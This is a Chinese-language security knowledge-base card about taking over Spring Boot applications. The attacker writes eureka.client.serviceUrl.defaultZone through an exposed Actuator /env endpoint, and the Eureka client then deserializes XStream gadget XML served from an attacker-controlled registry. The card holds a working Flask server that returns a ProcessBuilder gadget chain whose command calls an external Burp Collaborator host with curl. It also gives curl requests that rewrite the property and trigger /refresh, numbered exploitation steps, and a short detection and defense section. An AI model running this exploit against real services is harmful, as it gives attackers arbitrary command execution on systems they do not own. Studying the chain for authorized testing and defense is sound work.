---
id: web-java-framework-spring-actuator-eureka-client-xstream-deserialization-rce
title: Spring Boot Actuator env 篡改 eureka.client.serviceUrl.defaultZone：Eureka 客户端从恶意注册中心 XStream 反序列化 RCE
type: scenario
domain: web
path: web/java/framework/spring
technique: actuator-env-eureka-client-xstream-deserialization-rce
tags:
- java
- spring
- spring-boot
- actuator
- eureka
- xstream
- deserialization
- rce
cve: []
severity: critical
confidence: high
affected_versions: eureka-client < 1.8.7（原文标注）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V902
  verified_at: '2026-11-17T11:51:43+08:00'
  notes: 已对照原文全文与29张图片核对：原文明确标注 eureka-client < 1.8.7（正文第454行），Flask 恶意注册中心脚本与原文逐行一致（NativeString/Base64Data/XmlDataSource/CipherInputStream/FilterIterator/ProcessBuilder）；图21为 /env 写入 defaultZone，图22为 Flask 收到 /xxxxxsuibiantianxx/apps/ 请求，触发路径 env+refresh 与原文一致；与既有 MySQL JDBC autoDeserialize 卡为不同属性与 sink，非同一条链。未验证点：PoC 未本机执行，eureka-client 版本区间仅按原文标注未独立复现。
url: /docs/web/java/framework/spring/web-java-framework-spring-actuator-eureka-client-xstream-deserialization-rce/
draft: false
kb_aliases:
- eureka xstream deserialization
- eureka.client.serviceUrl.defaultZone RCE
- Actuator env 改 eureka 地址
- springboot-eureka-xstream-rce
- Eureka 注册中心 XML 反序列化
---

## 一句话结论

Actuator 的 `/env` 可写且 `/refresh` 可达、目标又是 Eureka 客户端时，把 `eureka.client.serviceUrl.defaultZone` 改成攻击者控制的 HTTP 服务并刷新；Eureka 客户端会向新地址拉取注册信息，并用 XStream 反序列化返回的 XML，攻击者返回 XStream gadget XML 即可在目标进程执行任意命令。原文标注受影响版本为 eureka-client < 1.8.7。

## 原理

- **可控点**：`eureka.client.serviceUrl.defaultZone` 是 Eureka 客户端配置的注册中心地址，属于普通 Spring 属性；Actuator `/env`（1.x）或 `/actuator/env`（2.x）允许 POST 修改属性值，`/refresh` 触发配置刷新与相关组件重建。
- **数据流**：Eureka 客户端在注册、心跳、拉取注册表时会向 `defaultZone` 指定的服务地址发起 HTTP 请求（如 `/apps/`、`/apps/<APP>` 等）；旧版 eureka-client 使用 XStream 解析这些返回的 XML（注册表序列化格式）。
- **为什么能 RCE**：XStream 旧版本默认允许 XML 中通过 `class=` 属性实例化任意类并反射赋值；攻击者把注册中心响应替换为 XStream 恶意 XML（例如 NativeString→Base64Data→XmlDataSource→CipherInputStream→FilterIterator→ImageIO$ContainsFilter→ProcessBuilder.start 一类链），Eureka 客户端 `fromXML` 时触发 gadget，执行命令。本篇依赖的 gadget 元素与 CVE-2020-26217 链一致，区别在投递入口是 Eureka 客户端的注册中心响应。
- **版本条件**：原文标注 eureka-client < 1.8.7；演示项目为 Spring Boot 1.x/2.x 均可配置 /env 的 LandGrey 靶场。较新的 eureka-client 引入 XStream 安全框架/白名单后该链不再成立。
- **后续影响**：因为 Eureka 客户端会周期性请求注册中心，若恶意配置不恢复，命令会被反复触发且应用持续报错，测试后需还原 `defaultZone` 并再次 refresh。

## 触发条件

- 目标为 Spring Boot 应用，Actuator `/env`（1.x）或 `/actuator/env`（2.x）未授权可写，且 `/refresh`（1.x）或 `/actuator/refresh`（2.x）可访问。
- classpath 存在 eureka-client 且版本 < 1.8.7（原文标注），应用作为 Eureka 客户端会向 `defaultZone` 发请求。
- 攻击者的 HTTP 服务可被目标出站访问。
- Spring Boot 2.x 默认只暴露 health/info 时，需要目标显式 `management.endpoints.web.exposure.include` 包含 env、refresh（本链前提是配置暴露过宽）。

## 利用步骤

1. 版本/端点识别：访问 `/actuator/env` 返回属性列表为 2.x，`/env` 为 1.x；确认 env 可写、refresh 可用（从 `/mappings`、`/actuator` 或响应判断）。
2. 记录原有 `eureka.client.serviceUrl.defaultZone` 值，便于事后恢复。
3. 在攻击机启动返回恶意 XStream XML 的 HTTP 服务（原文用 Flask 对所有路径返回 payload）。
4. 写入配置：
   - 1.x：`POST /env`，表单 `eureka.client.serviceUrl.defaultZone=http://attacker:8090/xxxxx`
   - 2.x：`POST /actuator/env`，JSON `{"name":"eureka.client.serviceUrl.defaultZone","value":"http://attacker:8090/xxxxx"}`
5. 触发刷新：`POST /refresh` 或 `POST /actuator/refresh`；Eureka 客户端重建并向攻击者服务发请求（原文 Flask 日志可见 `/xxxxx/apps/`、`/xxxxx/apps/UNKNOWN` 等请求），返回 XML 被 XStream 解析后执行命令。
6. 观察 DNSlog/HTTP 日志与命令副作用；测试完成后把 `defaultZone` 改回原值并再次 refresh，避免持续执行与报错。

## PoC

恶意注册中心（原文 Flask 脚本，返回 XStream gadget XML；命令以 DNSlog 验证）：

```python
from flask import Flask, Response

app = Flask(__name__)

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>', methods=['GET', 'POST'])
def catch_all(path):
    command = "curl i5o45whthqsvd5uhahnx5p0z9qfh36.burpcollaborator.net"
    xml = """<linked-hash-set>
  <jdk.nashorn.internal.objects.NativeString>
    <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data">
      <dataHandler>
        <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource">
          <is class="javax.crypto.CipherInputStream">
            <cipher class="javax.crypto.NullCipher">
              <serviceIterator class="javax.imageio.spi.FilterIterator">
                <iter class="javax.imageio.spi.FilterIterator">
                  <iter class="java.util.Collections$EmptyIterator"/>
                  <next class="java.lang.ProcessBuilder">
                    <command><string>/bin/bash</string><string>-c</string><string>{command}</string></command>
                    <redirectErrorStream>false</redirectErrorStream>
                  </next>
                </iter>
                <filter class="javax.imageio.ImageIO$ContainsFilter">
                  <method><class>java.lang.ProcessBuilder</class><name>start</name><parameter-types/></method>
                  <name>foo</name>
                </filter>
                <next class="string">foo</next>
              </serviceIterator>
              <lock/>
            </cipher>
            <input class="java.lang.ProcessBuilder$NullInputStream"/>
            <ibuffer></ibuffer>
          </is>
        </dataSource>
      </dataHandler>
    </value>
  </jdk.nashorn.internal.objects.NativeString>
</linked-hash-set>""".format(command=command)
    return Response(xml, mimetype='application/xml')

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8090)
```

写入与触发（1.x 表单；2.x 改 JSON 与 `/actuator` 前缀）：

```bash
curl -H 'Content-Type: application/x-www-form-urlencoded' -X POST \
  --data "eureka.client.serviceUrl.defaultZone=http://attacker:8090/xxxxx" \
  http://target/env
curl -X POST http://target/refresh
```

说明：靶场为原文 LandGrey/SpringBootVulExploit 的 springboot-eureka-xstream-rce；实际利用需在授权环境验证，并注意恢复原配置。

## 变体与关联

- 关联 [[web-java-deserialization-xstream-cve-2020-26217-nashorn-base64data-filteriterator-processbuilder]]：本篇投递的 XML 复用了同一条 XStream gadget（NativeString/Base64Data/FilterIterator/ProcessBuilder），该卡详述 gadget 内部调用链与 XStream 版本条件。
- 关联 [[web-java-framework-spring-actuator-bootstrap-location-yaml-rce]] 与 [[web-java-framework-spring-actuator-env-datasource-url-mysql-jdbc-deserialization]]：同为“Actuator env 写属性 + refresh 触发下游组件反序列化/加载”的利用模式，仅属性与 sink 不同。
- 变体：eureka 客户端若以 HTTPS/带 Basic 认证连接注册中心，`defaultZone` 可写成 `http://user:pass@host/eureka/`；认证凭据也可从 `/actuator/env` 或 heapdump 中获取后用于篡改。
- 变体：同类“注册中心/配置中心地址可控”入口还有 Nacos、Apollo、Spring Cloud Config 等，原理都是让客户端从攻击者地址拉取并被解析。
- 边界：eureka-client 升级到带 XStream 安全框架的版本、`/env` 只读或需认证、`/refresh` 关闭、目标不能出站时，该链不成立。

## 检测与防御

- 检测：`/env` 出现 `eureka.client.serviceUrl.defaultZone` 写入且值为外部 IP/域名；随后 `/refresh` 调用与应用对陌生注册中心地址的出站请求；目标日志出现 Eureka 连接失败/重试与 XStream 解析异常。
- 防御：Actuator env/refresh 端点必须鉴权且默认不暴露（只开 health/info）；`eureka.client.serviceUrl.defaultZone` 走配置中心与部署基线，不允许运行时修改。
- 升级 eureka-client 到 ≥1.8.7（原文标注）及以上并启用 XStream 安全框架/白名单；禁止应用解析不可信 XML。
- 网络侧限制应用出站，只允许访问既定注册中心地址；对 Eureka 客户端指向的域名做白名单与 DNS 监控。
